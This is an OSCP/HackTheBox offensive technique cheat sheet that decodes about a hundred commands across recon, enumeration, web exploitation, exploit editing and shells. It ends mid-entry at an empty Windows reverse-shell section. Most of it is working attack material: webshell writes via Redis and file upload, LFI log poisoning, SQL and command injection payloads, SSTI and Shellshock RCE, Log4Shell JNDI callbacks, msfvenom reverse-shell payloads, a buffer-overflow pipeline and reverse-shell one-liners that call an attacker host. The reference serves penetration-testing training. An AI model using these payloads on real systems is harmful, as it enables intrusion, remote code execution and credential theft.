# Command Arsenal

> OSCP offensive technique reference — every command decoded

A searchable reference of the offensive techniques that recur across the OSCP / HTB box methodology, each decoded piece-by-piece. Legend: $IP = the target, 10.10.14.x / $LHOST = you (tun0).

**How to use:** jump to a phase below, or just `Ctrl-F` / use GitHub's file search for a keyword (`nmap`, `smb`, `kerberoast`, `suid` …) — every technique is tagged, so a search for a tool name surfaces each place it's used.

*128 techniques · generated 2026-11-29*

## Contents

- [Recon](#recon) (3)
- [Enumeration](#enumeration) (29)
- [Web Exploitation](#web-exploitation) (18)
- [Finding and Modifying Exploits](#finding-and-modifying-exploits) (5)
- [Access and Shells](#access-and-shells) (9)
- [File Transfers](#file-transfers) (6)
- [Password Attacks](#password-attacks) (6)
- [Linux Privesc](#linux-privesc) (13)
- [Windows Privesc](#windows-privesc) (11)
- [Active Directory](#active-directory) (20)
- [Pivoting and Tunneling](#pivoting-and-tunneling) (8)


## Recon

### Ping sweep a subnet
`tags:` host-discovery, nmap, ping, sweep, subnet

```bash
nmap -sn 10.10.10.0/24 -oA nmap/hosts
```

- `-sn` — no port scan - host discovery only (ICMP + ARP + a couple of probes)
- `10.10.10.0/24` — the whole /24, i.e. .0 to .255
- `-oA` — save normal/greppable/XML output under one basename

**Why:** First move on a lab network or an AD range: find which hosts are alive before you scan ports. On a local segment ARP makes this reliable even when ICMP is filtered.

### ARP scan on the local segment
`tags:` host-discovery, arp, netdiscover, layer2

```bash
sudo netdiscover -r 10.10.10.0/24
```

- `-r` — range to scan
- `sudo` — raw ARP needs root

**Why:** ARP can't be firewalled on your own broadcast domain, so this finds hosts that drop ICMP. Only works when you're layer-2 adjacent (same VLAN / VPN segment).

### fping fast liveness check
`tags:` host-discovery, fping, sweep, scriptable

```bash
fping -asgq 10.10.10.0/24
```

- `-a` — show only alive hosts
- `-s` — print stats at the end
- `-g` — generate the target list from the range
- `-q` — quiet - no per-probe noise

**Why:** Pipe the alive list straight into a scan loop. Lighter than nmap when you only need 'who's up'.


## Enumeration

### Two-stage Nmap (the hero scan)
`tags:` nmap, port-scan, tcp, recon, enumeration

```bash
nmap -p- --min-rate 10000 -oA nmap/alltcp $IP
nmap -p 22,80,443 -sCV -oA nmap/scripts $IP
```

- `-p-` — all 65535 TCP ports
- `--min-rate 10000` — >=10k packets/sec so the full sweep finishes in ~30s, not 20 min
- `-sC` — run the default NSE script set
- `-sV` — version-detect each open service (-sCV = both)
- `-oA` — save all three output formats

**Why:** Running scripts against 65k ports is slow and loud. Find the open ports fast, then go deep on only those. This single pattern opens almost every box.

### UDP top-ports scan
`tags:` nmap, udp, snmp, tftp, port-scan

```bash
sudo nmap -sU --top-ports 100 -oA nmap/udp $IP
```

- `-sU` — UDP scan (needs root for raw sockets)
- `--top-ports 100` — the 100 most common UDP ports - a full -sU is painfully slow

**Why:** Services like SNMP (161), TFTP (69), IKE (500) and DNS live on UDP and never show in a TCP scan. SNMP in particular hands out a goldmine with the right community string.

### Nmap vuln / safe NSE scripts
`tags:` nmap, nse, vuln, scripts

```bash
nmap -sV --script vuln -oA nmap/vuln $IP
```

- `--script vuln` — run every NSE script in the 'vuln' category
- `-sV` — versions first so the scripts know what to test

**Why:** A quick CVE sanity check (e.g. ms17-010, shellshock, heartbleed). Treat hits as leads to verify by hand - NSE gives false positives and OSCP won't accept 'nmap said so'.

### Pin the hostname in /etc/hosts
`tags:` hosts, vhost, dns, web, etc-hosts

```bash
echo "10.10.10.10 box.htb www.box.htb" | sudo tee -a /etc/hosts
```

- `tee -a` — append the line to /etc/hosts (needs sudo)
- `box.htb www.box.htb` — every name the app uses - add them all

**Why:** Half of web boxes redirect or 403 until you reach them by name instead of IP (name-based virtual hosting). The moment you see a redirect to a hostname, add it here.

### Directory brute-force with feroxbuster
`tags:` feroxbuster, web, content-discovery, fuzzing, dirbusting

```bash
feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html
```

- `-u` — base URL
- `-w` — wordlist
- `-x php,txt,html` — append each extension to every word
- `(default)` — feroxbuster recurses automatically into every directory it finds

**Why:** Recursion is the point: it finds /admin, then immediately fuzzes inside /admin. Catch-all first tool for hidden paths, backups and panels.

### Directory brute-force with gobuster / ffuf
`tags:` gobuster, ffuf, web, content-discovery, fuzzing

```bash
gobuster dir -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -e .php,.txt
```

- `FUZZ` — ffuf's injection marker - replaced by each word
- `-x / -e` — extensions to append
- `-u` — target URL

**Why:** Same job, different tools - have a backup when one chokes on a weird server. ffuf is faster and its filters (-fc, -fs, -mc) are better for noisy apps.

### Virtual-host (vhost) fuzzing
`tags:` ffuf, vhost, subdomain, web, host-header, fuzzing

```bash
ffuf -u http://$IP -H "Host: FUZZ.box.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 1234
```

- `-H "Host: FUZZ.box.htb"` — fuzz the Host header - same IP, different sites
- `-fs 1234` — filter out the default-response size so only real vhosts show
- `-w` — subdomain wordlist

**Why:** One IP can serve many apps keyed on the Host header. First run it, note the baseline response size, then set -fs to that size to hide the noise. Add every hit to /etc/hosts.

**Gotcha:** If -fs hides everything, the baseline varies per request - switch to filtering by word count (-fw) or line count (-fl) instead.

### Parameter fuzzing
`tags:` ffuf, parameter, web, fuzzing, lfi, idor

```bash
ffuf -u 'http://$IP/index.php?FUZZ=key' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0
```

- `?FUZZ=key` — fuzz the parameter name
- `-fs 0` — hide empty responses
- `burp-parameter-names.txt` — common GET/POST param names

**Why:** Finds hidden parameters that unlock LFI, IDOR or debug behaviour (?file=, ?debug=, ?admin=). The app often behaves differently the instant a known param appears.

### Fingerprint the web stack
`tags:` whatweb, nikto, web, fingerprint, recon

```bash
whatweb http://$IP
nikto -h http://$IP
```

- `whatweb` — identify CMS, framework, server, versions, headers
- `nikto -h` — scan for known-bad files, outdated software, misconfigs

**Why:** Thirty seconds that often names the CMS and version, which goes straight into searchsploit. nikto is noisy but surfaces /backup, default files and dangerous methods.

### WordPress enumeration
`tags:` wpscan, wordpress, web, cms, enumeration

```bash
wpscan --url http://$IP -e ap,at,u --plugins-detection aggressive
```

- `-e ap` — enumerate all plugins
- `-e at` — all themes
- `-e u` — users
- `--plugins-detection aggressive` — probe plugin paths directly, not just the homepage

**Why:** Vulnerable plugins are the usual way into WordPress. Enumerated usernames feed a password attack on /wp-login.php.

### SMB share listing
`tags:` smb, smbclient, smbmap, shares, enumeration, windows

```bash
smbclient -L //$IP/ -N
smbmap -H $IP -u guest
nxc smb $IP -u '' -p '' --shares
```

- `-L` — list shares
- `-N` — no password (null session)
- `-u '' -p ''` — null/anonymous creds
- `--shares / smbmap` — also show your READ/WRITE access per share

**Why:** Null and guest sessions still read shares on a huge number of boxes. smbmap/nxc tell you where you can WRITE, which is often the foothold (drop a payload, poison a share).

### Connect to and loot an SMB share
`tags:` smb, smbclient, download, loot, mget

```bash
smbclient //$IP/share -N
smb> prompt off
smb> recurse on
smb> mget *
```

- `prompt off` — don't ask y/n for every file
- `recurse on` — walk subdirectories
- `mget *` — download everything

**Why:** Grab the whole share in one go, then grep offline for passwords, configs, scripts and keys. Config files on open shares are a classic credential source.

### RID-cycle users over RPC
`tags:` rpcclient, rpc, users, enumeration, windows, smb

```bash
rpcclient -U "" -N $IP
rpcclient $> enumdomusers
rpcclient $> querydispinfo
```

- `-U "" -N` — null session, no password
- `enumdomusers` — list domain/local users (and their RIDs)
- `querydispinfo` — user descriptions - sometimes hold passwords

**Why:** A null RPC session often dumps the full user list, which becomes your spray list. Always read the description fields - admins leave 'default pw is ...' there.

### enum4linux-ng one-shot
`tags:` enum4linux, smb, windows, enumeration, rpc

```bash
enum4linux-ng -A $IP
```

- `-A` — do everything - users, groups, shares, policy, OS, RID cycling

**Why:** The fire-and-forget SMB/RPC enumerator. Run it while you look elsewhere; come back to a full picture of users, shares and password policy.

### NFS exports
`tags:` nfs, showmount, mount, enumeration, linux

```bash
showmount -e $IP
sudo mount -t nfs $IP:/export /mnt/nfs -o nolock
```

- `showmount -e` — list exported NFS shares
- `mount -t nfs` — mount the export locally
- `-o nolock` — skip the lock manager (avoids hangs)

**Why:** Open exports are read/write loot. If root_squash is off you can plant a SUID binary as root here - see the Linux Privesc entry for the full chain.

### SNMP walk
`tags:` snmp, snmpwalk, udp, enumeration, community-string

```bash
snmpwalk -v2c -c public $IP
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25
```

- `-v2c` — SNMP version 2c
- `-c public` — the community string (default 'public'/'private')
- `1.3.6.1.4.1.77.1.2.25` — the OID for the Windows user list

**Why:** SNMP leaks processes (with command-line passwords), listening ports, software and user accounts. Brute the community string with onesixtyone if 'public' fails.

### LDAP anonymous bind
`tags:` ldap, ldapsearch, enumeration, active-directory

```bash
ldapsearch -x -H ldap://$IP -s base namingcontexts
ldapsearch -x -H ldap://$IP -b "dc=box,dc=htb"
```

- `-x` — simple (anonymous) auth
- `-H` — the LDAP URI
- `-s base namingcontexts` — ask the server for its base DN first
- `-b` — search base to dump

**Why:** Ask the server for its naming context, then dump it. Anonymous LDAP often reveals users, groups and sometimes passwords in description fields on AD boxes.

### DNS zone transfer
`tags:` dns, dig, axfr, zone-transfer, enumeration

```bash
dig axfr box.htb @$IP
dnsrecon -d box.htb -n $IP -t axfr
```

- `axfr` — request a full zone transfer
- `@$IP` — ask this specific DNS server
- `-d / -n` — domain / nameserver

**Why:** A misconfigured DNS server hands over every record - subdomains, internal hosts, mail servers - in one request. Instant map of the environment.

### Anonymous FTP
`tags:` ftp, anonymous, enumeration, download

```bash
ftp $IP      # user: anonymous  pass: anything
wget -r ftp://anonymous:anon@$IP/
```

- `anonymous` — the default anon username
- `wget -r` — recursively mirror the whole FTP tree

**Why:** Anonymous FTP is common and often world-writable. Readable = source code and creds; writable + a web root = drop a web shell.

### MSSQL foothold & xp_cmdshell
`tags:` mssql, mssqlclient, xp-cmdshell, database, rce, impacket

```bash
mssqlclient.py box.htb/user:pass@$IP -windows-auth
SQL> EXEC sp_configure 'show advanced options',1; RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
SQL> EXEC xp_cmdshell 'whoami';
```

- `mssqlclient.py -windows-auth` — log into MSSQL (1433) with domain/local creds
- `sp_configure 'xp_cmdshell',1` — re-enable the command-exec stored procedure
- `EXEC xp_cmdshell 'cmd'` — run OS commands as the SQL service account

**Why:** MSSQL service accounts usually hold SeImpersonate, so xp_cmdshell RCE feeds straight into a Potato to SYSTEM. Also try 'enable_xp_cmdshell' in nxc's mssql module.

### SMTP username enumeration
`tags:` smtp, smtp-user-enum, email, users, enumeration, port-25

```bash
smtp-user-enum -M VRFY -U users.txt -t $IP
smtp-user-enum -M RCPT -U users.txt -t $IP
```

- `-M VRFY` — ask the mail server to verify a mailbox exists
- `-M RCPT` — fallback method when VRFY is disabled
- `-U / -t` — username list / target

**Why:** Port 25 will often confirm which usernames are real before you spray them anywhere else. Valid names feed AS-REP roasting and SSH/SMB spraying.

### Kerberos user enumeration (kerbrute)
`tags:` kerbrute, kerberos, active-directory, users, enumeration, stealth

```bash
kerbrute userenum -d box.htb --dc $IP users.txt
```

- `userenum` — validate usernames via Kerberos pre-auth responses
- `-d / --dc` — domain / domain controller
- `(stealth)` — a bad username and a bad password look different to the KDC

**Why:** The quiet way to find valid AD accounts: pure username enumeration doesn't log a failed logon and doesn't touch lockout counters. Confirmed users then go to AS-REP roasting or a careful spray.

**Gotcha:** userenum is safe for lockout; 'kerbrute passwordspray' is NOT - that one tries a password and counts against lockout.

### Unauthenticated Redis
`tags:` redis, redis-cli, nosql, rce, enumeration, port-6379

```bash
redis-cli -h $IP
$IP:6379> info
$IP:6379> config set dir /var/www/html
$IP:6379> config set dbfilename shell.php
$IP:6379> set x '<?php system($_GET["c"]); ?>'
$IP:6379> save
```

- `info` — version + whether it's a replica/master (and if auth is off)
- `config set dir / dbfilename` — point Redis' save path at a web root
- `save` — writes the key contents to that file - now a webshell

**Why:** Redis on 6379 with no password lets you write arbitrary files: a webshell into a web root, or an SSH key into ~/.ssh/authorized_keys. One of the cleanest unauth-to-RCE chains.

### rsync module enumeration
`tags:` rsync, file-transfer, enumeration, port-873, anonymous

```bash
rsync -av --list-only rsync://$IP/
rsync -av rsync://$IP/share/ ./loot/
```

- `--list-only` — list the exposed modules without downloading
- `rsync://$IP/share/` — pull (or push) a module's contents
- `port 873` — rsync daemon - frequently anonymous

**Why:** Exposed rsync modules leak files and sometimes allow writing - drop a cron or an authorized_keys where it syncs. Always list first, then pull anything readable for offline grep.

### DNS subdomain brute-force
`tags:` dns, gobuster, subdomain, enumeration, bruteforce

```bash
gobuster dns -d box.htb -r $IP -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

- `dns` — brute-force real DNS records, not vhosts
- `-d` — the parent domain
- `-r $IP` — use the box's DNS server as the resolver

**Why:** When a zone transfer is refused, brute the names instead. Different from vhost fuzzing: this resolves actual DNS records (and can reveal internal hosts the DNS server knows about).

### MSSQL linked servers & impersonation
`tags:` mssql, linked-server, impersonation, database, rce, lateral-movement

```bash
SQL> SELECT srvname FROM master..sysservers;                 -- find linked servers
SQL> EXEC ('sp_configure ''xp_cmdshell'',1; RECONFIGURE; EXEC xp_cmdshell ''whoami''') AT [LINKED\SRV];
SQL> EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER;             -- impersonate if you have IMPERSONATE
```

- `sysservers / linked server` — this DB can run queries on another DB server
- `EXEC (...) AT [LINKED]` — run commands (incl. xp_cmdshell) on the linked box
- `EXECUTE AS LOGIN = 'sa'` — escalate to sysadmin when you hold IMPERSONATE on it

**Why:** MSSQL often trusts other MSSQL servers. Hop across linked servers - frequently landing in a higher-privileged (sysadmin) context on the next hop - and run xp_cmdshell there.

### SNMP write (rw community to RCE)
`tags:` snmp, snmpset, rce, enumeration, udp, net-snmp

```bash
snmpwalk -v2c -c public $IP nsExtendObjects      # is NET-SNMP EXTEND present?
# with a READ-WRITE community string, register and run a command via the EXTEND MIB:
snmpset -v2c -c <rw-community> $IP ...nsExtend... s /bin/sh ...   # runs as the snmpd user (often root)
```

- `rw community` — a writable string (not just 'public') is the prerequisite
- `NET-SNMP EXTEND MIB` — lets you define a command the agent will execute
- `runs as snmpd` — usually root - straight to a privileged RCE

**Why:** SNMP isn't only read-only recon. A writable community plus the NET-SNMP EXTEND feature lets you register a command the agent runs for you - commonly as root.

### Authenticated LDAP / domain dump
`tags:` ldapdomaindump, ldap, active-directory, nxc, enumeration, credentials

```bash
ldapdomaindump -u 'box.htb\user' -p pass $IP -o loot/
nxc ldap $IP -u user -p pass --users --groups
nxc ldap $IP -u user -p pass --users | grep -i 'description\|pwd'
```

- `ldapdomaindump` — dump users/groups/computers/policies to HTML+JSON+grep files
- `one credential` — all of this unlocks the moment you have any valid domain login
- `description fields` — admins still hide passwords here - always read them

**Why:** The fastest full map of the domain once you hold a single credential: every user, group, computer and the password policy, in files you can grep offline.

### SMB sessions & where you're admin
`tags:` nxc, crackmapexec, smb, sessions, loggedon, lateral-movement

```bash
nxc smb $IP -u user -p pass --sessions --loggedon-users
nxc smb targets.txt -u user -p pass            # '(Pwn3d!)' = local admin there
nxc smb targets.txt -u user -H <NTLM> --shares
```

- `--loggedon-users` — who is active on a host (whose creds you could steal there)
- `sweep a target list` — nxc prints (Pwn3d!) on every host your creds are local admin
- `-H <NTLM>` — sweep with a hash instead of a password

**Why:** Point your one credential at the whole subnet: nxc tells you exactly which hosts you're already local admin on, and which have privileged users logged in to harvest.


## Web Exploitation

### Local File Inclusion (LFI)
`tags:` lfi, web, path-traversal, file-read, php

```bash
http://$IP/index.php?page=../../../../etc/passwd
http://$IP/index.php?page=....//....//....//etc/passwd
```

- `../` — climb one directory; stack enough to reach filesystem root
- `....//` — bypass a naive one-pass strip of '../'

**Why:** Read any file the web user can: /etc/passwd to enumerate users, app configs for DB creds, SSH keys. Confirm with /etc/passwd, then pivot to RCE (log poisoning / wrappers below).

**Gotcha:** If the extension is appended (page=../../etc/passwd.php), try a null byte on old PHP or a path-truncation/wrapper trick.

### LFI to RCE via PHP wrappers
`tags:` lfi, rce, php-filter, php-wrapper, web, base64

```bash
php://filter/convert.base64-encode/resource=index.php
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
```

- `php://filter/convert.base64-encode` — read PHP source without executing it (leaks secrets)
- `resource=` — the file to read
- `data://...base64,` — smuggle a <?php system($_GET['c']);?> payload as the 'file'

**Why:** Two jobs: the filter wrapper exfiltrates source code (find hardcoded creds/logic); the data wrapper turns a read into code execution when allow_url_include is on.

### LFI to RCE via log poisoning
`tags:` lfi, rce, log-poisoning, web, php

```bash
curl http://$IP/ -A "<?php system(\$_GET['c']); ?>"
http://$IP/index.php?page=/var/log/apache2/access.log&c=id
```

- `-A "<?php...?>"` — write PHP into the User-Agent, which the server logs
- `page=/var/log/.../access.log` — then include the log so the PHP runs
- `&c=id` — the command, read by $_GET['c']

**Why:** When you can include a file but not upload one, poison a file the server writes (access log, mail, /proc/self/environ) with PHP, then include it.

### Manual UNION SQL injection
`tags:` sqli, sql-injection, union, web, database, manual

```bash
' ORDER BY 5-- -
' UNION SELECT 1,2,3,4,5-- -
' UNION SELECT 1,username,password,4,5 FROM users-- -
```

- `' ` — break out of the string context
- `ORDER BY n` — find the column count - error when n is too high
- `UNION SELECT` — bolt your own row onto the result set
- `-- -` — comment out the rest of the original query

**Why:** OSCP bans sqlmap, so do it by hand: count columns, find which ones print, then pull data from information_schema. Manual SQLi also teaches you exactly what the app is doing.

**Gotcha:** Column count must match and types must be compatible - use NULLs (UNION SELECT NULL,NULL,...) if numbers error out.

### Command injection
`tags:` command-injection, rce, web, injection

```bash
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 $(id)
127.0.0.1 `id`
```

- `;` — command separator - run mine after theirs
- `|` — pipe their output into my command
- `` $( ) / ` ` `` — command substitution - works even inside quotes

**Why:** Anywhere user input hits a shell (ping tools, converters, filename handlers). Confirm with a clean command like id, then go to a reverse shell.

**Gotcha:** Blind? Prove it out-of-band: `ping -c1 10.10.14.x` and watch tcpdump, or `curl 10.10.14.x/$(whoami)` on your http server.

### File upload bypass
`tags:` file-upload, web-shell, rce, web, bypass

```bash
shell.phtml / shell.php5 / shell.pHp
Content-Type: image/png  (keep PHP body)
GIF89a;<?php system($_GET['c']); ?>
```

- `.phtml/.php5/.pHp` — alternate PHP extensions a blocklist may miss
- `Content-Type: image/png` — fake the MIME type past a weak check
- `GIF89a;` — a magic-byte prefix so content-sniffing thinks it's an image

**Why:** Chain the bypasses: wrong extension check, MIME check, magic-byte check - defeat each in turn. Once uploaded, browse to it and you have RCE.

### Server-Side Template Injection (SSTI)
`tags:` ssti, rce, web, jinja2, template

```bash
{{7*7}}        -> 49 confirms
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

- `{{7*7}}` — if it renders 49, templates evaluate your input
- `__globals__['os'].popen` — walk Python internals to reach os and run a command

**Why:** Probe with a math expression per engine ({{7*7}}, ${7*7}, #{7*7}). A hit usually means full RCE via the language's object model.

### Default / reused credentials
`tags:` credentials, default-creds, web, login, auth

```bash
admin:admin  admin:password  tomcat:s3cret  root:root
(try looted creds everywhere - web, SSH, SMB, DB)
```

- `looted creds everywhere` — credential reuse across services is the #1 lateral move

**Why:** Before brute-forcing, try defaults and anything you've already looted. A password found in a config file almost always unlocks a second service.

### Server-Side Request Forgery (SSRF)
`tags:` ssrf, web, cloud, metadata, internal, gopher

```bash
http://$IP/fetch?url=http://127.0.0.1:8080/admin
http://$IP/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

- `url=http://127.0.0.1:...` — make the server hit its own internal-only services
- `169.254.169.254` — the cloud metadata endpoint - leaks IAM creds on AWS
- `gopher://` — smuggle raw bytes to talk to Redis/MySQL/SMTP internally

**Why:** Turn the server into your proxy to reach things you can't: internal admin panels, cloud metadata, and port scans of the internal network.

**Gotcha:** Filter blocking 'localhost'/'127.0.0.1'? Try 127.1, 0177.0.0.1, 2130706433 (decimal), or [::1].

### XML External Entity (XXE)
`tags:` xxe, web, xml, file-read, ssrf, svg

```bash
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><name>&xxe;</name></root>
# source read:  php://filter/convert.base64-encode/resource=index.php
```

- `<!ENTITY xxe SYSTEM "file://...">` — define an entity that points at a local file
- `&xxe;` — reference it so the parser inlines the file into the response
- `php://filter` — base64-wrap source so XML-breaking chars survive

**Why:** Any XML sink - SOAP APIs, file uploads that parse .docx/.svg/.xml - can be coerced into reading local files or making SSRF requests. Confirm with /etc/passwd.

### Insecure deserialization
`tags:` deserialization, web, ysoserial, java, php, rce

```bash
java -jar ysoserial.jar CommonsCollections5 'bash -c {echo,BASE64}|{base64,-d}|bash' | base64 -w0
# PHP: craft an O:<len>:"Class":... gadget hitting __wakeup/__destruct
```

- `ysoserial <gadget>` — build a serialized object that runs code when deserialized
- `CommonsCollections5` — a common Java gadget chain - try several
- `base64 blob` — paste into the cookie/param/ViewState that the app deserializes

**Why:** Apps that unserialize user data (Java ViewState/JSF, PHP objects, .NET) run your gadget on load.

**Gotcha:** Tell-tale signs: a Java serialized blob base64-decodes to bytes starting 'rO0AB'; .NET ViewState starts with a long base64 beginning with '/w' or 'AAEA'.

### IDOR / broken access control
`tags:` idor, access-control, web, authorization, privilege-escalation

```bash
GET /api/user/1   ->   GET /api/user/2
POST /update {"role":"user"}   ->   {"role":"admin"}
forced browse:  /admin  /api/admin  /user/2/invoice
```

- `swap the id` — access another object you shouldn't (horizontal)
- `change the role/flag` — grant yourself more rights (vertical)
- `forced browsing` — hit privileged endpoints directly - no link needed

**Why:** No server-side ownership check means the ID in the request is the only thing guarding the data. Increment it, tamper roles, and brute hidden endpoints.

### Tomcat manager WAR deploy
`tags:` tomcat, war, jsp, web, rce, default-creds

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f war -o s.war
curl --upload-file s.war "http://tomcat:s3cret@$IP:8080/manager/text/deploy?path=/s"
curl http://$IP:8080/s/   # triggers the shell
```

- `/manager/text/deploy` — the authenticated deploy endpoint
- `-f war` — package the JSP shell as a deployable web app
- `tomcat:s3cret` — try default creds: tomcat/tomcat, admin/admin, tomcat/s3cret

**Why:** Authenticated Tomcat manager = RCE: deploy a JSP webshell as a WAR, then browse to it. Brute /manager/html with the default credential list first.

### Jenkins Groovy script console
`tags:` jenkins, groovy, web, rce, ci

```bash
// at /script :
String host="10.10.14.x";int port=443;String cmd="/bin/bash";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port); /* wire streams */
```

- `/script` — Jenkins' Groovy console - runs code as the Jenkins user
- `ProcessBuilder` — spawn a process = OS command execution
- `(auth)` — often weak/default creds, sometimes anonymous

**Why:** Reaching /script is instant RCE. Even without it, the build-step configuration lets you run shell commands. Jenkins usually runs as a privileged service account.

### Werkzeug / Flask debug console
`tags:` werkzeug, flask, python, web, rce, debug

```bash
http://$IP/console   (if debug=True)
# or trigger an error to get the interactive traceback + PIN prompt
```

- `/console` — Werkzeug's interactive Python shell when debug mode is on
- `PIN` — derivable from machine details leaked in tracebacks
- `debug=True` — the misconfiguration - never meant for production

**Why:** A Flask app left in debug mode exposes a Python console = RCE. If it's PIN-locked, the PIN is computable from information the traceback itself leaks (username, machine-id, module path).

### Exposed .git directory dump
`tags:` git, git-dumper, web, source-disclosure, secrets

```bash
git-dumper http://$IP/.git/ ./loot
cd loot && git log -p | grep -iE 'pass|secret|key|token'
```

- `git-dumper` — reconstruct the repo from an exposed .git/ folder
- `git log -p` — read the full history - deleted secrets still live in old commits
- `grep` — sweep for credentials and keys

**Why:** Developers deploy the .git folder by accident constantly. Dumping it gives you the full source (find the logic/vulns) and often credentials buried in the commit history.

### Shellshock (CVE-2014-6271)
`tags:` shellshock, cgi, bash, web, rce, cve

```bash
curl -H "User-Agent: () { :;}; echo; /bin/bash -i >& /dev/tcp/10.10.14.x/443 0>&1" http://$IP/cgi-bin/status
```

- `() { :;};` — a bash function definition - the trigger
- `; <command>` — bash runs whatever trails the definition
- `/cgi-bin/` — look here: CGI scripts pass headers into bash's environment

**Why:** Any CGI that shells out runs your payload because vulnerable bash executes code trailing a function definition in an environment variable. Smuggle it in User-Agent, Cookie or Referer.

### Log4Shell (CVE-2021-44228)
`tags:` log4shell, log4j, jndi, java, web, rce, cve

```bash
# inject into any logged field (header, username, search):
${jndi:ldap://10.10.14.x:1389/a}
# serve the payload: JNDIExploit / rogue-jndi on :1389
```

- `${jndi:ldap://...}` — makes vulnerable Log4j do a JNDI lookup
- `JNDI server` — responds with a reference to a remote Java class
- `(result)` — the app downloads and executes that class = RCE

**Why:** If a Java app logs attacker-controlled input, this string turns a log line into code execution. Try it in User-Agent, X-Forwarded-For and any form field; watch your JNDI server for the hit.


## Finding and Modifying Exploits

### Search for a public exploit
`tags:` searchsploit, exploit-db, cve, exploits

```bash
searchsploit "apache 2.4"
searchsploit -m 50383
searchsploit -p 50383
```

- `searchsploit <terms>` — search the offline Exploit-DB mirror
- `-m <id>` — mirror (copy) the exploit into the current dir
- `-p <id>` — print the full path + URL

**Why:** Map the exact service version (from -sV) to a known exploit. Copy it locally with -m so you can read and edit it before running - never run exploit code blind.

### Read before you run - edit the exploit
`tags:` exploit, modify, rhost, lhost, shellcode

```bash
# in the script, fix these before running:
RHOST / target IP + port
LHOST / LPORT  (your tun0 IP)
payload / shellcode, and any hardcoded URL or path
```

- `RHOST/LHOST` — point it at the box and at YOU
- `payload` — swap in your own reverse-shell/command
- `hardcoded paths` — exploit authors leave /tmp, usernames, offsets baked in

**Why:** Most Exploit-DB scripts don't work out of the box. Read the whole thing, understand what it does, then set the target, your listener, and the payload. This is explicitly an OSCP skill.

### Compile a C exploit (Linux + Windows)
`tags:` gcc, compile, mingw, exploit, cross-compile

```bash
gcc exploit.c -o exploit
i686-w64-mingw32-gcc exploit.c -o exploit.exe -lws2_32
```

- `gcc` — compile for Linux
- `i686-w64-mingw32-gcc` — cross-compile a Windows .exe from Kali
- `-lws2_32` — link the Windows sockets library (needed for network code)

**Why:** Kernel and privesc exploits usually ship as C source. Compile Linux ones on a matching glibc if you can; cross-compile Windows ones with mingw so you never need a Windows box.

### Generate payloads with msfvenom
`tags:` msfvenom, payload, reverse-shell, exe, elf, aspx

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f exe -o s.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f elf -o s.elf
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f war -o s.war
```

- `-p` — the payload (staged uses '/meterpreter', stageless '_reverse_tcp')
- `LHOST/LPORT` — your listener
- `-f` — output format: exe, elf, war, aspx, raw, psh
- `-o` — output file

**Why:** Build the right file for the target: exe/elf for native, war/aspx/jsp for app servers (Tomcat/IIS). Pair a non-meterpreter payload with a plain nc listener to stay inside OSCP's tooling limits.

**Gotcha:** Add '-e'/'-b' only if bad characters are a real problem - on OSCP most shells don't need an encoder, and encoders get flagged as 'just run metasploit' thinking.

### Windows stack buffer overflow (PEN-200 workflow)
`tags:` buffer-overflow, bof, eip, mona, msfvenom, exploit-dev

```bash
# 1) fuzz until the service crashes, 2) find the offset to EIP:
msf-pattern_create -l 3000
msf-pattern_offset -l 3000 -q <EIP_value>
# 3) confirm EIP control; 4) map bad chars, 5) find a JMP ESP:
!mona bytearray -b "\x00"
!mona jmp -r esp -cpb "\x00"
# 6) shellcode (msfvenom shellcode is allowed - this is NOT the Metasploit box):
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -b "\x00" -f python
# payload = "A"*offset + <JMP ESP addr, little-endian> + "\x90"*16 + shellcode
```

- `pattern_create/offset` — cyclic pattern -> exact bytes until you overwrite EIP
- `mona bytearray / -cpb` — compare memory to find bad chars, then pick a clean JMP ESP
- `JMP ESP` — a static address that jumps into your shellcode on the stack
- `-b "\x00"` — exclude bad chars from the shellcode

**Why:** The classic exploit-dev pipeline that still appears in PEN-200: fuzz, find the offset, control EIP, clear bad chars, redirect to a JMP ESP, land shellcode.

**Gotcha:** Identify ALL bad chars before choosing the JMP ESP address and generating shellcode - one missed bad char mangles your return address or payload and the exploit silently fails.


## Access and Shells

### Reverse shell one-liners (Linux)
`tags:` reverse-shell, bash, nc, python, shell, revshell

```bash
bash -i >& /dev/tcp/10.10.14.x/443 0>&1
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.x 443 >/tmp/f
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.10.14.x",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```

- `bash -i` — interactive bash
- `>& /dev/tcp/IP/PORT` — redirect all I/O to a TCP socket (bash's built-in networking)
- `0>&1` — wire stdin to that same socket
- `mkfifo` — named pipe - the portable version when /dev/tcp is unavailable

**Why:** The bash /dev/tcp one is cleanest when bash exists. The mkfifo one works on /bin/sh. The python one lands you a PTY immediately. Keep revshells.com in mind for other languages.

**Gotcha:** URL-encode the payload when sending it through a web parameter, or the &, ; and spaces will break it.

### Reverse shell one-liners (Windows)
`tags:` reverse-shell, powershell, windows, shell, revshell

```bash
